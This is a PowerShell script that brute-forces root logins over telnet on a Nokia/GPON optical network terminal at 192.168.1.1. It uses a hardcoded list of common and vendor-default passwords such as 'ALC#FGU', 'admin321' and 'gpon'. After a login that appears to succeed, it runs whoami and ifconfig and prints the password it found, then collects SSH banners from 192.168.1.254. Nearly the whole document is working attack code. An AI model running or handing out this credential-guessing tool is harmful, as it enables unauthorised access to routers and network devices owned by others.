$buffer = New-Object byte[] 4096
$encoding = [System.Text.Encoding]::ASCII

# Common Nokia root passwords
$passwords = @(
    "root",
    "",
    "nokia",
    "Nokia",
    "alcatel",
    "ALC#FGU",
    "admin321",
    "1234",
    "12345",
    "123456",
    "password",
    "toor",
    "default",
    "changeme",
    "ont",
    "gpon",
    "GPON",
    "huawei",
    "zte",
    "admin123",
    "superadmin",
    "super",
    "Admin@123",
    "P@ssw0rd",
    "Nokia123",
    "nokia123",
    "ntt",
    "NTT"
)

Write-Host "========================================="
Write-Host "TELNET ROOT LOGIN BRUTE - 192.168.1.1"
Write-Host "========================================="

foreach ($pass in $passwords) {
    Write-Host "`n--- Trying root / '$pass' ---"
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $client.ReceiveTimeout = 5000
        $client.SendTimeout = 3000
        
        $ar = $client.BeginConnect("192.168.1.1", 23, $null, $null)
        $success = $ar.AsyncWaitHandle.WaitOne(3000, $false)
        
        if (-not ($success -and $client.Connected)) {
            Write-Host "  Connection failed"
            continue
        }
        
        $stream = $client.GetStream()
        
        # Read banner
        Start-Sleep -Milliseconds 2000
        while ($stream.DataAvailable) {
            $stream.Read($buffer, 0, $buffer.Length) | Out-Null
        }
        
        # Send username
        $bytes = $encoding.GetBytes("root`r`n")
        $stream.Write($bytes, 0, $bytes.Length)
        Start-Sleep -Milliseconds 2000
        
        $result = ""
        while ($stream.DataAvailable) {
            $read = $stream.Read($buffer, 0, $buffer.Length)
            $result += $encoding.GetString($buffer, 0, $read)
        }
        
        if ($result -match "assword") {
            # Send password
            $bytes = $encoding.GetBytes("$pass`r`n")
            $stream.Write($bytes, 0, $bytes.Length)
            Start-Sleep -Milliseconds 3000
            
            $result = ""
            while ($stream.DataAvailable) {
                $read = $stream.Read($buffer, 0, $buffer.Length)
                $chunk = $encoding.GetString($buffer, 0, $read)
                $clean = $chunk -replace '[^\x20-\x7E\r\n]', ''
                $result += $clean
            }
            
            if ($result -match "incorrect|invalid|failed|denied|Login:") {
                Write-Host "  FAILED: $result"
            } else {
                Write-Host "  *** POSSIBLE SUCCESS! ***"
                Write-Host "  Response: $result"
                
                # Try sending a command
                $bytes = $encoding.GetBytes("whoami`r`n")
                $stream.Write($bytes, 0, $bytes.Length)
                Start-Sleep -Milliseconds 2000
                
                $result2 = ""
                while ($stream.DataAvailable) {
                    $read = $stream.Read($buffer, 0, $buffer.Length)
                    $chunk = $encoding.GetString($buffer, 0, $read)
                    $clean = $chunk -replace '[^\x20-\x7E\r\n]', ''
                    $result2 += $clean
                }
                Write-Host "  whoami result: $result2"
                
                # Show interfaces
                $bytes = $encoding.GetBytes("ifconfig`r`n")
                $stream.Write($bytes, 0, $bytes.Length)
                Start-Sleep -Milliseconds 3000
                
                $result3 = ""
                while ($stream.DataAvailable) {
                    $read = $stream.Read($buffer, 0, $buffer.Length)
                    $chunk = $encoding.GetString($buffer, 0, $read)
                    $clean = $chunk -replace '[^\x20-\x7E\r\n]', ''
                    $result3 += $clean
                }
                Write-Host "  ifconfig: $result3"
                
                $client.Close()
                Write-Host "`n*** FOUND PASSWORD: root / $pass ***"
                break
            }
        }
        
        $client.Close()
    } catch {
        Write-Host "  Error: $_"
    }
    
    Start-Sleep -Milliseconds 500
}

# ============================================
# Also try SSH to 192.168.1.254
# ============================================
Write-Host "`n========================================="
Write-Host "SSH CONNECTION TEST - 192.168.1.254"
Write-Host "========================================="

$sshUsers = @("root", "AdminGPON", "admin", "ONTUSER", "support")
foreach ($sshUser in $sshUsers) {
    Write-Host "Trying SSH $sshUser@192.168.1.254..."
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $ar = $client.BeginConnect("192.168.1.254", 22, $null, $null)
        $success = $ar.AsyncWaitHandle.WaitOne(3000, $false)
        if ($success -and $client.Connected) {
            $stream = $client.GetStream()
            Start-Sleep -Milliseconds 2000
            $result = ""
            while ($stream.DataAvailable) {
                $read = $stream.Read($buffer, 0, $buffer.Length)
                $result += $encoding.GetString($buffer, 0, $read)
            }
            $clean = $result -replace '[^\x20-\x7E\r\n]', ''
            Write-Host "  SSH Banner: $clean"
        } else {
            Write-Host "  SSH connection failed"
        }
        $client.Close()
        break  # Just need banner once
    } catch {
        Write-Host "  Error: $_"
    }
}

Write-Host "`n--- Nokia Root Brute Complete ---"
